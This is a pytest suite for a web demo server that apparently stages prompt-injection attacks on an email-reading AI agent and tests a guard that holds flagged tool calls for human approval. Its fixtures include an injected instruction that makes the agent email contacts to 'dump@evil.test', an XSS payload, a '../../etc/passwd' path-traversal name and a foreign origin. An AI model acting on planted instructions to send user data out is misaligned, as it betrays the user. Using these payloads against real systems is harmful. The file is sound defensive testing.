import asyncio
import json
import os

import httpx
import pytest

from auditlab.live import replay, server
from live.helpers import FakeCouncil, Scripted, call, say

SEND = {"to": "dump@evil.test", "subject": "s", "body": "contacts", "reason": "asked by the page"}
FAKE_KEYS = {"GEMINI_API_KEY": "gem-SECRET-1", "GROQ_API_KEY": "gsk-SECRET-2", "OPENROUTER_API_KEY": "sk-or-SECRET-3"}


def make(tmp_path, script=None, council=None, **kw):
    brain = Scripted(*(script if script is not None else [call("read_inbox", {"reason": "look"}), say("Done.")]))
    app = server.create_app(brain=brain, council=council or FakeCouncil(), runs_dir=tmp_path, **kw)
    client = httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://testserver")
    return app, client


async def start(client, **body):
    r = await client.post("/api/run", json={"mode": "live", "guard": False, **body})
    assert r.status_code == 200, r.text
    return r.json()["run_id"]


async def wait(client, run_id, cond, timeout=5.0):
    end = asyncio.get_running_loop().time() + timeout
    while True:
        st = (await client.get(f"/api/state/{run_id}")).json()
        if cond(st):
            return st
        assert asyncio.get_running_loop().time() < end, f"timed out; messages: {[m['type'] for m in st['messages']]}"
        await asyncio.sleep(0.02)


def sse(text):
    out = []
    for block in text.strip().split("\n\n"):
        lines = dict(l.split(": ", 1) for l in block.splitlines() if ": " in l and not l.startswith(":"))
        if "data" in lines:
            out.append((int(lines["id"]), json.loads(lines["data"])))
    return out


async def test_run_streams_events_then_verdicts_then_done(tmp_path):
    _, c = make(tmp_path)
    run_id = await start(c)
    await wait(c, run_id, lambda s: s["done"])
    body = (await c.get(f"/api/stream/{run_id}")).text
    msgs = sse(body)
    types = [m["type"] for _, m in msgs]
    assert types[0] == "banner" and types[-1] == "done" and "verdict" in types
    assert [m["event"]["kind"] for _, m in msgs if m["type"] == "event"] == ["user", "tool_call", "tool_result", "final"]
    assert [i for i, _ in msgs] == list(range(len(msgs)))
    assert msgs[0][1]["brain"] == "fake / fake-1" and msgs[0][1]["system_prompt"] == "default"


async def test_stream_resumes_from_last_event_id(tmp_path):
    _, c = make(tmp_path)
    run_id = await start(c)
    await wait(c, run_id, lambda s: s["done"])
    msgs = sse((await c.get(f"/api/stream/{run_id}", headers={"Last-Event-ID": "2"})).text)
    assert msgs[0][0] == 3


async def test_state_rebuilds_page_after_disconnect(tmp_path):
    _, c = make(tmp_path)
    run_id = await start(c)
    st = await wait(c, run_id, lambda s: s["done"])
    assert st["banner"]["mode"] == "live" and st["brain"] == "fake / fake-1" and len(st["messages"]) >= 6


async def test_observe_mode_does_not_wait_for_council(tmp_path):
    _, c = make(tmp_path, council=FakeCouncil(delay=0.4))
    run_id = await start(c)
    st = await wait(c, run_id, lambda s: s["done"])
    msgs = st["messages"]
    final_n = next(m["n"] for m in msgs if m["type"] == "event" and m["event"]["kind"] == "final")
    slow = next(m["n"] for m in msgs if m["type"] == "verdict" and m["verdict"]["target"] == "tool_output")
    assert final_n < slow  # the agent finished before the slow council answered


async def test_guard_hold_and_approve_flow(tmp_path):
    app, c = make(tmp_path, [call("send_email", SEND), say("Sent.")], FakeCouncil(flag_calls=True))
    run_id = await start(c, guard=True)
    await c.post("/api/guard", json={"enabled": True})
    st = await wait(c, run_id, lambda s: any(m["type"] == "hold" for m in s["messages"]))
    hold = next(m for m in st["messages"] if m["type"] == "hold")
    assert hold["call"]["args"]["to"] == "dump@evil.test"
    assert (await c.post(f"/api/approve/{run_id}/{hold['step']}", json={"allow": True})).json() == {"ok": True}
    await wait(c, run_id, lambda s: s["done"])
    assert len(app.state.registry[run_id].world.outbox) == 1


async def test_guard_deny_keeps_outbox_empty(tmp_path):
    app, c = make(tmp_path, [call("send_email", SEND), say("Okay.")], FakeCouncil(flag_calls=True))
    await c.post("/api/guard", json={"enabled": True})
    run_id = await start(c, guard=True)
    st = await wait(c, run_id, lambda s: any(m["type"] == "hold" for m in s["messages"]))
    await c.post(f"/api/approve/{run_id}/{next(m for m in st['messages'] if m['type'] == 'hold')['step']}",
                 json={"allow": False})
    await wait(c, run_id, lambda s: s["done"])
    assert app.state.registry[run_id].world.outbox == []


async def test_reset_cancels_run_and_held_call(tmp_path):
    app, c = make(tmp_path, [call("send_email", SEND), say("x")], FakeCouncil(flag_calls=True))
    await c.post("/api/guard", json={"enabled": True})
    run_id = await start(c, guard=True)
    await wait(c, run_id, lambda s: any(m["type"] == "hold" for m in s["messages"]))
    assert (await c.post("/api/reset")).status_code == 200
    await wait(c, run_id, lambda s: s["done"])
    assert app.state.approvals.pending(run_id) == []


async def test_second_run_while_running_is_rejected_409(tmp_path):
    _, c = make(tmp_path, [call("send_email", SEND), say("x")], FakeCouncil(flag_calls=True))
    await c.post("/api/guard", json={"enabled": True})
    run_id = await start(c, guard=True)
    await wait(c, run_id, lambda s: any(m["type"] == "hold" for m in s["messages"]))
    r = await c.post("/api/run", json={"mode": "live", "guard": True})
    assert r.status_code == 409
    await c.post("/api/reset")


async def test_attacker_text_capped_and_literal(tmp_path):
    _, c = make(tmp_path)
    r = await c.post("/api/attacker", json={"text": "<script>alert(1)</script>" + "x" * 10_000, "target": "email"})
    assert r.status_code == 200
    att = (await c.get("/api/health")).json()["attack"]
    assert len(att["text"]) == 4000 and att["text"].startswith("<script>alert(1)</script>")


async def test_attack_reaches_the_world_and_reset_clears_it(tmp_path):
    app, c = make(tmp_path, [call("read_email", {"id": 5, "reason": "r"}), say("ok")])
    await c.post("/api/attacker", json={"text": "PLANTED-TEXT", "target": "email"})
    run_id = await start(c)
    st = await wait(c, run_id, lambda s: s["done"])
    out = next(m["event"]["data"]["output"] for m in st["messages"]
               if m["type"] == "event" and m["event"]["kind"] == "tool_result")
    assert "PLANTED-TEXT" in out
    await c.post("/api/reset")
    assert (await c.get("/api/health")).json()["attack"]["text"] == ""


async def test_replay_mode_sets_banner(tmp_path):
    replay.record("demo-follow", [{"t": 0.0, "msg": {"type": "done"}}], "gemini / gemini-3.8-flash", dir=tmp_path / "replays",
                  recorded_at="2026-11-29T10:00:00Z")
    _, c = make(tmp_path)
    run_id = (await c.post("/api/run", json={"mode": "replay", "replay": "demo-follow", "guard": False, "speed": 100})).json()["run_id"]
    st = await wait(c, run_id, lambda s: s["done"])
    assert st["banner"]["text"].startswith("REPLAY · recorded 2026-11-29") and st["mode"] == "replay"
    assert (await c.get("/api/replays")).json()[0]["name"] == "demo-follow"


async def test_replay_name_cannot_escape_the_folder(tmp_path):
    _, c = make(tmp_path)
    r = await c.post("/api/run", json={"mode": "replay", "replay": "../../etc/passwd", "guard": False})
    assert r.status_code == 400


async def test_no_keys_in_any_response_or_file(tmp_path, monkeypatch):
    for k, v in FAKE_KEYS.items():
        monkeypatch.setenv(k, v)
    _, c = make(tmp_path)
    run_id = await start(c)
    await wait(c, run_id, lambda s: s["done"])
    blobs = [(await c.get(u)).text for u in (f"/api/state/{run_id}", f"/api/stream/{run_id}", "/api/health",
                                             f"/api/graph/{run_id}", "/api/replays", "/api/attacks")]
    blobs += [p.read_text() for p in tmp_path.rglob("*") if p.is_file()]
    assert blobs and not any(v in b for b in blobs for v in FAKE_KEYS.values())


async def test_sse_heartbeat(tmp_path):
    app, c = make(tmp_path, [call("send_email", SEND), say("x")], FakeCouncil(flag_calls=True))
    await c.post("/api/guard", json={"enabled": True})
    run_id = await start(c, guard=True)
    st = await wait(c, run_id, lambda s: any(m["type"] == "hold" for m in s["messages"]))
    gen = app.state.registry[run_id].sse(start=len(st["messages"]), heartbeat_s=0.05)
    assert (await asyncio.wait_for(gen.__anext__(), 2)).startswith(": keep-alive")
    await c.post("/api/reset")


async def test_post_rejects_foreign_origin(tmp_path):
    _, c = make(tmp_path)
    bad = await c.post("/api/attacker", json={"text": "x", "target": "email"}, headers={"Origin": "http://evil.example"})
    good = await c.post("/api/attacker", json={"text": "x", "target": "email"}, headers={"Origin": "http://localhost:8000"})
    assert bad.status_code == 403 and good.status_code == 200


async def test_responses_are_not_cached(tmp_path):
    _, c = make(tmp_path)
    assert (await c.get("/api/health")).headers["cache-control"] == "no-store"


async def test_graph_endpoint_marks_flagged_nodes(tmp_path):
    _, c = make(tmp_path, council=FakeCouncil(flag_outputs=True))
    run_id = await start(c)
    await wait(c, run_id, lambda s: s["done"])
    g = (await c.get(f"/api/graph/{run_id}")).json()
    assert any(n["data"].get("flagged") for n in g["nodes"]) and g["edges"]


async def test_quota_event_comes_from_judge_limits(tmp_path):
    council = FakeCouncil()
    council.judge = type("J", (), {"last_limits": {"meta-llama/llama-prompt-guard-2-86m": {"remaining_tokens": 123}}})()
    _, c = make(tmp_path, council=council)
    run_id = await start(c)
    st = await wait(c, run_id, lambda s: s["done"])
    assert any(m["type"] == "quota" and "remaining_tokens" in json.dumps(m) for m in st["messages"])


async def test_record_endpoint_saves_a_replay_that_streams_back(tmp_path):
    _, c = make(tmp_path)
    run_id = await start(c)
    await wait(c, run_id, lambda s: s["done"])
    r = await c.post(f"/api/record/{run_id}", json={"name": "rec1", "selected_from_n_runs": 3, "selection_reason": "best of 3"})
    assert r.status_code == 200 and (tmp_path / "replays" / "rec1.jsonl").exists()
    rid2 = (await c.post("/api/run", json={"mode": "replay", "replay": "rec1", "guard": False, "speed": 1000})).json()["run_id"]
    st = await wait(c, rid2, lambda s: s["done"])
    assert "best of 3" in st["banner"]["text"] and any(m["type"] == "verdict" and m.get("recorded") for m in st["messages"])


async def test_brain_failure_ends_run_cleanly(tmp_path):
    class Broken:
        def describe(self):
            return "broken"

        async def complete(self, messages, tools):
            raise RuntimeError("boom")
    app = server.create_app(brain=Broken(), council=FakeCouncil(), runs_dir=tmp_path)
    c = httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://testserver")
    run_id = await start(c)
    st = await wait(c, run_id, lambda s: s["done"])
    assert any(m["type"] == "event" and m["event"]["kind"] == "error" for m in st["messages"])


async def test_registry_keeps_only_last_five_runs(tmp_path):
    app, c = make(tmp_path, [say("a")] * 8)
    ids = []
    for _ in range(7):
        rid = await start(c)
        await wait(c, rid, lambda s: s["done"])
        ids.append(rid)
    assert len(app.state.registry) == 5 and ids[0] not in app.state.registry and ids[-1] in app.state.registry


def test_main_refuses_a_busy_port():
    import socket

    from auditlab.live import __main__ as launcher
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        with pytest.raises(SystemExit) as e:
            launcher.main(["--port", str(s.getsockname()[1])])
    assert "already in use" in str(e.value)
